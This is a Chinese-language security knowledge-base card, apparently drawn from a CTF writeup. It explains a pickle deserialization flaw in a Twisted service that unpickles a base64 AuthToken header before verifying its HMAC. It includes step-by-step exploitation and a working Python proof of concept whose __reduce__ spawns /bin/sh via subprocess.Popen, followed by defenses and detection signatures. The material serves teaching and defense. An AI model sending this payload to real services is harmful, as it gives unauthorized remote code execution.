---
id: web-python-deserialization-auth-token-header-pickle-loads-before-hmac-rce
title: Twisted 协议服务 AuthToken 头 base64+cPickle.loads 在 HMAC 校验前反序列化：__reduce__ 返回 subprocess.Popen 直接 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: auth-token-header-pickle-loads-before-hmac-popen-rce
tags:
- python
- pickle
- deserialization
- rce
- twisted
- base64
- hmac
- reduce
- subprocess
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:52:40+08:00'
  notes: 已对照原文全文核对：verifyAuth() 先 token = cPickle.loads(base64.b64decode(headers[AuthToken])) 再 check_hmac(token[signature], token[data], getSecretKey()) 的校验顺序与原文代码一致；RunBinSh.__reduce__ 返回 (subprocess.Popen, ((/bin/sh,),)) 与原文一致；Twisted SSL 监听、AuthToken 头均为原文内容；原文未给版本与 CVE，未设 affected_versions；原文出处链接（CTF writeup）未入卡。
url: /docs/web/python/deserialization/web-python-deserialization-auth-token-header-pickle-loads-before-hmac-rce/
draft: false
kb_aliases:
- AuthToken pickle 反序列化
- cPickle.loads base64 header RCE
- pickle 在 HMAC 校验前反序列化
- __reduce__ subprocess.Popen 载荷
- Twisted pickle RCE
---

## 一句话结论

自定义协议服务在 `verifyAuth()` 里先 `token = cPickle.loads(base64.b64decode(headers['AuthToken']))`，之后才 `check_hmac(token['signature'], token['data'], getSecretKey())`：反序列化发生在 HMAC 校验之前，攻击者无需密钥，只要把 `__reduce__` 返回 `(subprocess.Popen, (('/bin/sh',),))` 的对象 `cPickle.dumps` 再 base64 塞进 `AuthToken` 头，`loads` 时就执行命令（异常被 `except` 吞掉也无妨，命令已执行）。

## 原理

- **pickle 的 `__reduce__` 是代码执行原语**：`pickle` 允许对象通过 `__reduce__()` 声明如何被还原——返回 `(callable, args_tuple)`，`loads` 时按此元组重建对象并调用 `callable(*args)`。`class RunBinSh: def __reduce__(self): return (subprocess.Popen, (('/bin/sh',),))` 在反序列化瞬间调用 `subprocess.Popen('/bin/sh')`。
- **为什么不能直接 dumps 一个 Popen 对象**：已创建的 `subprocess.Popen` 实例不可 pickle，所以用自定义类在 `__reduce__` 里返回目标 callable。
- **校验顺序错误**：`token = cPickle.loads(...)` 在 `check_hmac(...)` 之前。即便 HMAC 校验失败抛 `AuthenticationFailed`（并被外层 `except` 吞掉），反序列化及其中的 `Popen` 已经执行——校验形同虚设。
- **base64 不是防护**：`base64.b64decode` 只是传输编码，不提供完整性/类型约束；pickle 官方警告就是从未知来源 unpickle 等价于执行任意代码。
- **原文场景**：Twisted `protocol.Protocol.dataReceived` 状态机在收完 headers 后调 `verifyAuth(headers)`，`headers['AuthToken']` 经 base64 解码后直接 `cPickle.loads`，监听走 SSL。

## 触发条件

- 服务把不可信来源（协议头/字段/参数）的数据 `base64` 解码后进入 `pickle.loads`/`cPickle.loads`。
- 反序列化发生在签名/HMAC/认证校验之前，或根本没有校验。
- 网络可达（原文为 Twisted SSL 监听服务）。

## 利用步骤

1. 定义带 `__reduce__` 的类返回 `(subprocess.Popen, (('/bin/sh',),))`（或任意命令）。
2. `base64.b64encode(cPickle.dumps(RunBinSh()))` 得到载荷字符串。
3. 在协议头发送 `AuthToken: <base64>`（原文 `verifyAuth` 从 `headers['AuthToken']` 取）。
4. 服务端 `cPickle.loads` 时触发 `Popen`；如需交互式 shell，见同文 fd 猜测卡（Popen 指定 socket fd）或改用反弹 shell。

## PoC

```python
import cPickle
import subprocess
import base64

class RunBinSh(object):
    def __reduce__(self):
        return (subprocess.Popen, (('/bin/sh',),))

print base64.b64encode(cPickle.dumps(RunBinSh()))
```

```text
AuthToken: <上面的 base64>
```

## 变体与关联

- 同类 pickle 入口卡：[[web-python-deserialization-cookie-base64-pickle-loads-rce]]（Cookie 值 base64 → pickle.loads）、[[web-python-deserialization-pickle-blacklist-miss-subprocess-run-opcode]]（黑名单漏 subprocess）、[[web-python-deserialization-pickle-exec-global-key-overwrite-hmac-cookie-forge]]（pickle 覆盖 HMAC 密钥）等。
- 关联：同文获取交互式 shell 的 fd 猜测技巧见 [[ctf-web-twisted-popen-fd-guess-socket-interactive-shell]]。
- 变体：`__reduce__` 可用 `os.system`、`builtins.eval`、`(os.popen, ...)` 等；协议不限 HTTP，任何 header/字段/base64 进入 `pickle.loads` 都可套用；校验放前面（先 HMAC 后 loads）即不成立。

## 检测与防御

- 不要把 pickle 用于不可信数据：改用 JSON / 结构化格式；必须 pickle 时先验签再反序列化（`check_hmac` 在 `loads` 之前），并使用 `RestrictedUnpickler.find_class` 白名单。
- 检测：请求头/协议字段出现 `gASV...`/`Y24...` 等 base64 后含 `csubprocess`/`cposix`/`cbuiltins` 的 pickle 特征；服务端出现 `subprocess.Popen` 起 `/bin/sh` 的异常子进程。
- 审计关注点：凡 `loads`/`load`/`unserialize` 在鉴权、验签之前的代码路径都按高危处理。
